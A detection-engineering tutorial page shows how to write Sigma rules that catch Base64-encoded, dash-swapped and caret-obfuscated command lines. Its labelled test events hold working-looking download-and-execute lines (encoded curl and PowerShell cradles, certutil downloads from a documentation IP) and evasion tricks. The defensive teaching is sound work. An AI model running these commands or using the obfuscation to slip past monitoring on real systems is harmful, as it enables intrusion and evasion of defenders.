---
icon: hunt
title: Hidden command lines
description: Match Base64-encoded commands, disguised switches and escaped program names, and exclude safe ones without leaving a gap.
badges: ["base64offset", "wide", "windash", "re", "filters"]
---

Attackers rarely type a download URL or a tool name in plain text. They Base64-encode the command, swap `-` for `/` or a Unicode dash, or scatter carets through the program name, and the command still runs. A rule that matches one literal spelling misses all of them.

This page fixes each trick with a Sigma modifier, then moves the exclusions into [filter files](/docs/pipelines#filters-for-exclusions) keyed on something the attacker does not control.

> [!TIP] Do this
> 1. Search encoded text with `CommandLine|base64offset|contains`, and add `wide` for PowerShell: `CommandLine|wide|base64offset|contains`.
> 2. Write every Windows switch with a hyphen and `windash`. Use `re|i` for caret and quote escaping, always next to an exact `Image` condition.
> 3. Exclude by parent process or path in a filter file, never by command-line content the attacker writes. Convert with `sigma convert -t splunk --filter filters/ rules/`.

## How Base64 works

Base64 takes the input three bytes at a time, splits the 24 bits into four groups of six, and maps each group to one character of `A-Z`, `a-z`, `0-9`, `+` and `/`. For `htt`, the bytes `0x68 0x74 0x74` become the groups 26, 7, 17 and 52, which are `aHR0`. The trailing `p` starts a new group and is padded with `=`, so `http` encodes to `aHR0cA==`. Hover a character in the explorer to trace its bits.

<Base64Explorer text="http" :offsets="false" />

Two facts follow. The encoded text shares no characters with the original, so `contains: 'http'` never matches it. Each output character also mixes bits from neighbouring bytes, so the encoding of a word depends on what comes before it.

## The naive rule

The rule below looks for URLs on Linux command lines. Each test event decodes a script and pipes it into a shell.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="7-10"
title: URL hidden in Base64
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains:
      - 'http://'
      - 'https://'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker pipes a base64 curl download into sh, URL at offset 2", "CommandLine": "echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveC5zaCB8IHNo | base64 -d | sh"},
  {"_expect": true, "_note": "An attacker pipes a base64 wget download into bash, URL at offset 1", "CommandLine": "echo d2dldCAtcU8tIGh0dHBzOi8vMjAzLjAuMTEzLjcveSB8IGJhc2g= | base64 -d | bash"},
  {"_expect": true, "_note": "An attacker uses Python to fetch a base64 URL, encoded at offset 0", "CommandLine": "python3 -c \"import base64,urllib.request;urllib.request.urlopen(base64.b64decode('aHR0cDovLzIwMy4wLjExMy43L3o=').decode())\""},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "CommandLine": "echo dXB0aW1l | base64 -d | sh"}
]
```

Only the harmless event passes, and for the wrong reason. Before reading on, try to fix the rule in the editor. Add `|base64` between `CommandLine` and `|contains` and watch the completion bar.

## Fixing it with `base64offset`

The `base64` modifier encodes the whole value once, padding included, so `http://` becomes `aHR0cDovLw==`. That only matches text that encodes exactly `http://`, so your edit still matches nothing. The URL can also sit at any position in a group of three bytes, which gives three different encodings.

| Bytes before `http://` | Example command | What `http://` becomes |
| --- | --- | --- |
| A multiple of 3 | `http://203.0.113.7/z` | `aHR0cDovL` |
| One more than a multiple of 3 | `wget -qO- https://...` (10 bytes) | `h0dHA6Ly`, or `h0dHBzOi8v` for https |
| Two more than a multiple of 3 | `curl -s http://...` (8 bytes) | `odHRwOi8v` |

Move `http://` along by one or two bytes below. The dashed edge characters mix in neighbouring bits, and the solid middle is the fragment `base64offset` searches for.

<Base64Explorer text="http://" :offset="1" />

Change `|base64` to `|base64offset` in the editor and all four events pass. The fixed rule is below.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="7-10"
title: URL hidden in Base64
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|base64offset|contains:
      - 'http://'
      - 'https://'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker pipes a base64 curl download into sh, URL at offset 2", "CommandLine": "echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveC5zaCB8IHNo | base64 -d | sh"},
  {"_expect": true, "_note": "An attacker pipes a base64 wget download into bash, URL at offset 1", "CommandLine": "echo d2dldCAtcU8tIGh0dHBzOi8vMjAzLjAuMTEzLjcveSB8IGJhc2g= | base64 -d | bash"},
  {"_expect": true, "_note": "An attacker uses Python to fetch a base64 URL, encoded at offset 0", "CommandLine": "python3 -c \"import base64,urllib.request;urllib.request.urlopen(base64.b64decode('aHR0cDovLzIwMy4wLjExMy43L3o=').decode())\""},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "CommandLine": "echo dXB0aW1l | base64 -d | sh"}
]
```

Two values became six wildcard patterns in the converted query. Hand-writing them invites a missing offset, and that mistake never raises an error. Use plain `base64` only for values that always start the encoded text, such as a fixed file header.

## PowerShell and UTF-16

PowerShell's [`-EncodedCommand`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pwsh) takes Base64 of UTF-16LE text, so every ASCII letter carries a zero byte. The `wide` modifier converts the value to UTF-16LE before `base64offset` encodes it. Matching the encoded content also sidesteps the switch spellings `-e`, `-ec` and `-enc`.

A monitoring agent calls `http://127.0.0.1` every few minutes with an encoded command. The first attempt excludes it by the local URL.

```sigma live targets="splunk,kusto@microsoft_xdr,esql@ecs_windows" focus="15-19"
title: Encoded PowerShell fetches a URL
id: 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_url:
    CommandLine|wide|base64offset|contains:
      - 'http://'
      - 'https://'
  filter_local:
    CommandLine|wide|base64offset|contains:
      - 'http://localhost'
      - 'http://127.0.0.1'
  condition: all of selection_* and not filter_local
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker launches hidden encoded PowerShell from cmd to download and run a script", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYQAuAHAAcwAxACcAKQA="},
  {"_expect": true, "_note": "An attacker runs encoded pwsh from cmd to download an exe over HTTPS", "Image": "C:\\Program Files\\PowerShell\\7\\pwsh.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "pwsh -enc JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYgAnADsAaQB3AHIAIAAkAHUAIAAtAE8AdQB0AEYAaQBsAGUAIAAkAGUAbgB2ADoAVABFAE0AUABcAGIALgBlAHgAZQA="},
  {"_expect": false, "_note": "The Contoso monitor agent runs encoded PowerShell to check a localhost health endpoint", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\Contoso\\Monitor\\monitor-agent.exe", "CommandLine": "powershell -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADIANwAuADAALgAwAC4AMQA6ADgAMAA4ADAALwBoAGUAYQBsAHQAaAAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcA"},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "powershell -enc RwBlAHQALQBQAHIAbwBjAGUAcwBzACAAfAAgAFMAbwByAHQALQBPAGIAagBlAGMAdAAgAEMAUABVACAALQBEAGUAcwBjAGUAbgBkAGkAbgBnAA=="},
  {"_expect": true, "_note": "An attacker hides a real download behind a decoy localhost request", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvADEAMgA3AC4AMAAuADAALgAxAC8AIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnADsAIABJAEUAWAAgACgAaQB3AHIAIABoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANwAvAGMAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACkALgBDAG8AbgB0AGUAbgB0AA=="}
]
```

The decoy requests `http://127.0.0.1/` first and then downloads a script from outside, so `filter_local` hides the real download. Any attacker who guesses the filter can add a local request and walk past it. Before reading on, try to fix it in the editor. The health check comes from a specific parent process, and the decoy does not.

## Excluding by parent

The parent process is something the attacker does not write into the command line. The exclusion belongs in a filter file, because the monitoring agent is a fact about this environment and will trip other PowerShell rules too. A [Sigma filter](https://sigmahq.io/docs/meta/filters.html) names the rules it applies to by `id` and adds its condition to each at conversion time.

```sigma live targets="splunk,kusto@microsoft_xdr,esql@ecs_windows" focus="2"
title: Encoded PowerShell fetches a URL
id: 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_url:
    CommandLine|wide|base64offset|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker launches hidden encoded PowerShell from cmd to download and run a script", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYQAuAHAAcwAxACcAKQA="},
  {"_expect": true, "_note": "An attacker runs encoded pwsh from cmd to download an exe over HTTPS", "Image": "C:\\Program Files\\PowerShell\\7\\pwsh.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "pwsh -enc JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYgAnADsAaQB3AHIAIAAkAHUAIAAtAE8AdQB0AEYAaQBsAGUAIAAkAGUAbgB2ADoAVABFAE0AUABcAGIALgBlAHgAZQA="},
  {"_expect": false, "_note": "The Contoso monitor agent runs encoded PowerShell to check a localhost health endpoint", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\Contoso\\Monitor\\monitor-agent.exe", "CommandLine": "powershell -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADIANwAuADAALgAwAC4AMQA6ADgAMAA4ADAALwBoAGUAYQBsAHQAaAAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcA"},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "powershell -enc RwBlAHQALQBQAHIAbwBjAGUAcwBzACAAfAAgAFMAbwByAHQALQBPAGIAagBlAGMAdAAgAEMAUABVACAALQBEAGUAcwBjAGUAbgBkAGkAbgBnAA=="},
  {"_expect": true, "_note": "An attacker hides a real download behind a decoy localhost request", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvADEAMgA3AC4AMAAuADAALgAxAC8AIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnADsAIABJAEUAWAAgACgAaQB3AHIAIABoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANwAvAGMAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACkALgBDAG8AbgB0AGUAbgB0AA=="}
]
```
```yaml filter focus="6-12"
title: Contoso monitoring agent health checks
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10 # Encoded PowerShell fetches a URL
    - 3b6ab547-8ec2-4991-b9d2-2b06702a48d7 # PowerShell download cradle
  selection:
    ParentImage: 'C:\Program Files\Contoso\Monitor\monitor-agent.exe'
    CommandLine|wide|base64offset|contains: 'http://127.0.0.1'
  condition: not selection
```

All five events pass. The filter becomes a `NOT (...)` clause on the converted query, and the decoy still alerts because it runs under `cmd.exe`. When the agent trips another rule, add one ID to `rules:`.

The converted Splunk query for this rule and filter is 542 characters with nine encoded fragments. A reviewer cannot tell `http://127.0.0.1` from `http://127.0.0.2` in it, while in the filter file the same change is a one-line diff.

## Switches with many spellings

Windows hands each program its command line as one string, and many built-in tools accept `-`, `/` and Unicode dashes as switch characters. [Wietze Beukema's research](https://wietze.github.io/blog/windows-command-line-obfuscation) found many binaries that accept these substitutes. The `windash` modifier expands a value into all five forms.

| Character | Code point | Example |
| --- | --- | --- |
| Hyphen-minus | U+002D | `certutil -urlcache` |
| Slash | U+002F | `certutil /urlcache` |
| En dash | U+2013 | `certutil –urlcache` |
| Em dash | U+2014 | `certutil —urlcache` |
| Horizontal bar | U+2015 | `certutil ―urlcache` |

The rule below is a simplified [Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml), [T1105](https://attack.mitre.org/techniques/T1105/). Four events are the same download with different switch characters.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="10-13"
title: Certutil downloads a file
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains:
      - '-urlcache'
      - '-verifyctl'
  selection_url:
    CommandLine|contains: 'http'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker uses certutil with hyphen switches to download a payload", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker uses certutil with slash switches to download a payload", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe /urlcache /split /f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker swaps certutil hyphens for en dash characters to dodge matching", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe –urlcache –split –f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker prefixes certutil switches with horizontal bar characters to dodge matching", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe ―verifyctl ―f http://203.0.113.7/p.exe"},
  {"_expect": false, "_note": "A user dumps a downloaded root certificate with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -dump C:\\Users\\alice\\Downloads\\root.cer"}
]
```

Only the hyphen and the harmless dump pass. Before reading on, try to fix the rule with a single modifier on `CommandLine` in `selection_cli`.

## The `windash` fix

`CommandLine|windash|contains` writes each value once per switch character, so two values become ten patterns. A deployment agent also runs `certutil -urlcache` against an internal server. The last event is an attacker who appends the internal host name, so the exclusion keys on the parent process in a filter file.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="10-13"
title: Certutil downloads a file
id: 4b8f2d71-5c3e-4a6b-9e0d-7f1a2b3c4d5e
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|windash|contains:
      - '-urlcache'
      - '-verifyctl'
  selection_url:
    CommandLine|contains: 'http'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker uses certutil with hyphen switches to download a payload", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker uses certutil with slash switches to download a payload", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe /urlcache /split /f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker swaps certutil hyphens for en dash characters to dodge matching", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe –urlcache –split –f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker prefixes certutil switches with horizontal bar characters to dodge matching", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe ―verifyctl ―f http://203.0.113.7/p.exe"},
  {"_expect": false, "_note": "A user dumps a downloaded root certificate with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "certutil.exe -dump C:\\Users\\alice\\Downloads\\root.cer"},
  {"_expect": false, "_note": "The Contoso deploy agent downloads its update package with certutil from an internal host", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Program Files\\Contoso\\Deploy\\deploy-agent.exe", "CommandLine": "certutil.exe -urlcache -f http://deploy.contoso.com/pkg/agent-update.msi C:\\ProgramData\\Contoso\\agent-update.msi"},
  {"_expect": true, "_note": "An attacker appends the internal deploy host to a malicious URL as a decoy", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe /urlcache /f http://203.0.113.7/p.exe?deploy.contoso.com C:\\Users\\Public\\p.exe"}
]
```
```yaml filter focus="6-10"
title: Contoso deployment agent downloads
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 4b8f2d71-5c3e-4a6b-9e0d-7f1a2b3c4d5e # Certutil downloads a file
  selection:
    ParentImage: 'C:\Program Files\Contoso\Deploy\deploy-agent.exe'
  condition: not selection
```

All seven events pass. The filter compares the full parent path, because writing to `C:\Program Files` needs administrator rights, while a `deploy-agent.exe` in a download folder costs nothing. Use `windash` for every Windows switch, even on tools you believe accept one form. SigmaHQ does the same across its `certutil` rules.

## Carets and quotes

In `cmd.exe`, the caret is an escape character that cmd strips before running the command, so `c^e^r^t^u^t^i^l` runs `certutil`. Quotes work the same way: `"cer"tutil` finds `certutil.exe`. Because cmd strips them first, they only appear in the `cmd.exe` process event, which is where the rule must look.

> [!FIELD] FireEye, 2018
> Daniel Bohannon's [DOSfuscation write-up](https://cloud.google.com/blog/topics/threat-intelligence/dosfuscation-exploring-obfuscation-and-detection-techniques) observed that attackers add small amounts of obfuscation to payloads that were already detected, to break rigid rules. His Invoke-DOSfuscation framework generates thousands of obfuscated sample commands, which makes it a good source of test events for the rule below.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="10-11"
title: Cmd starts certutil
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\cmd.exe'
    - OriginalFileName: 'Cmd.Exe'
  selection_cli:
    CommandLine|contains: 'certutil'
  condition: all of selection_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker runs certutil through cmd to download a payload", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c certutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker breaks up certutil with carets that cmd strips before running", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c c^e^r^t^u^t^i^l -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker splits certutil with quotes that cmd removes before running", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c \"cer\"tutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker mixes carets, quotes and odd casing to hide certutil from matching", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c C^eR\"tU\"t^iL /urlcache /f http://203.0.113.7/p.exe p.exe"},
  {"_expect": false, "_note": "A user copies a root certificate file to a backup drive with cmd", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c copy C:\\certs\\root.cer D:\\backup\\"}
]
```

The three obfuscated commands slip through. A caret can sit between any two letters, so `certutil` alone has 128 caret patterns before quotes. Before reading on, try to replace `contains` with a regular expression that allows any number of carets or quotes between the letters. Use the `re` modifier, and add `|i` for case.

## Regular expressions with `re`

The pattern below reads as the letters of `certutil`, each followed by zero or more carets or quotes. Without `|i` it misses `C^eR"tU"t^iL`, because `re` is the one Sigma match that is case-sensitive by default.

```sigma live targets="splunk,esql,kusto@microsoft_xdr,eql,lucene" focus="10-11"
title: Cmd starts certutil, obfuscated or not
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\cmd.exe'
    - OriginalFileName: 'Cmd.Exe'
  selection_cli:
    CommandLine|re|i: 'c[\^"]*e[\^"]*r[\^"]*t[\^"]*u[\^"]*t[\^"]*i[\^"]*l'
  condition: all of selection_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker runs certutil through cmd to download a payload", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c certutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker breaks up certutil with carets that cmd strips before running", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c c^e^r^t^u^t^i^l -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker splits certutil with quotes that cmd removes before running", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c \"cer\"tutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker mixes carets, quotes and odd casing to hide certutil from matching", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c C^eR\"tU\"t^iL /urlcache /f http://203.0.113.7/p.exe p.exe"},
  {"_expect": false, "_note": "A user copies a root certificate file to a backup drive with cmd", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c copy C:\\certs\\root.cer D:\\backup\\"}
]
```

All five events pass. Keep the `Image` selection beside the regular expression, so the expensive match only runs on `cmd.exe` events. Switch targets to compare how each backend applies the pattern.

| Backend | How the pattern is applied | What to watch |
| --- | --- | --- |
| Splunk | A `\| regex` command after the base search | The base search must narrow the events first |
| ES\|QL | `rlike` with `.*(...).*`, and `(?i)` turned into `[cC]` classes | `rlike` must match the whole value |
| Lucene | `/.*(...).*/` on the field | A leading `.*` is one of the slowest Elasticsearch queries |
| EQL | `regex~` | Same leading-wildcard cost as Lucene |
| KQL | `matches regex` with `(?i)` | RE2 has no lookarounds or backreferences |

Keep to the regular expression subset the [Sigma specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md) allows: classes, alternation, groups, anchors and quantifiers.

## Layers behind the command line

Matching encoded or obfuscated text works around a missing log. With [script block logging](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows) on, PowerShell writes the decoded script to event 4104, and rules such as SigmaHQ's [Suspicious PowerShell Download](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/powershell/powershell_script/posh_ps_susp_download.yml) match plain text. Keep the process creation rule too, because many fleets never enable the logging and an administrator can turn it off.

> [!FIELD] Mandiant, 2016
> Matthew Dunwoody's [Greater Visibility Through PowerShell Logging](https://cloud.google.com/blog/topics/threat-intelligence/greater-visibility) pointed out that script block logging records de-obfuscated code as it runs, including commands passed with `-EncodedCommand` and code hidden with XOR or Base64. It is still the cheapest way to see what an encoded command did.

Beukema's [ArgFuscator](https://github.com/wietze/windows-command-line-obfuscation) also documents shorthand switches such as `/encod`, quotes inside arguments and invisible Unicode characters. No modifier covers them all, so give each risky tool a behaviour rule as well. For `certutil`, SigmaHQ's [Uncommon Network Connection Initiated By Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/network_connection/net_connection_win_certutil_initiated_connection.yml) fires on the connection itself. The [renamed binaries](/docs/deeper/renamed) and [network egress](/docs/deeper/egress) pages cover the other layers.

## Modifier reference

| Modifier | What it handles | Typical use |
| --- | --- | --- |
| `base64offset` | Base64 at any alignment | Encoded scripts, `-EncodedCommand`, `FromBase64String` arguments |
| `wide` | UTF-16LE, before any other encoding | PowerShell, registry values, .NET strings |
| `utf16be`, `utf16` | Big-endian UTF-16, or UTF-16 with a byte-order mark | Less common payloads and files |
| `windash` | `-`, `/` and the Unicode dash characters | Switches such as `-enc` and `/urlcache` |
| `re` | A regular expression | Carets, quotes and patterns wildcards cannot express |

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma specification: Modifiers](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md)
- [SigmaHQ: Filters](https://sigmahq.io/docs/meta/filters.html)
- [PowerShell: about_PowerShell_exe and -EncodedCommand](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_powershell_exe)
- [PowerShell: about_Logging_Windows](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows)
- [PowerShell: about_Pwsh](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pwsh)
- [Mandiant: Greater Visibility Through PowerShell Logging](https://cloud.google.com/blog/topics/threat-intelligence/greater-visibility)
- [Wietze Beukema: Windows command-line obfuscation](https://wietze.github.io/blog/windows-command-line-obfuscation)
- [windows-command-line-obfuscation on GitHub](https://github.com/wietze/windows-command-line-obfuscation)
- [Daniel Bohannon: DOSfuscation](https://cloud.google.com/blog/topics/threat-intelligence/dosfuscation-exploring-obfuscation-and-detection-techniques)
- [SigmaHQ: Suspicious Execution of Powershell with Base64](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_encode.yml)
- [SigmaHQ: Suspicious PowerShell Download](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/powershell/powershell_script/posh_ps_susp_download.yml)
- [SigmaHQ: Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml)
- [SigmaHQ: Potential Dosfuscation Activity](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_cmd_dosfuscation.yml)
- [ATT&CK T1027: Obfuscated Files or Information](https://attack.mitre.org/techniques/T1027/)
- [ATT&CK T1027.010: Command Obfuscation](https://attack.mitre.org/techniques/T1027/010/)
- [ATT&CK T1059.001: PowerShell](https://attack.mitre.org/techniques/T1059/001/)
- [ATT&CK T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
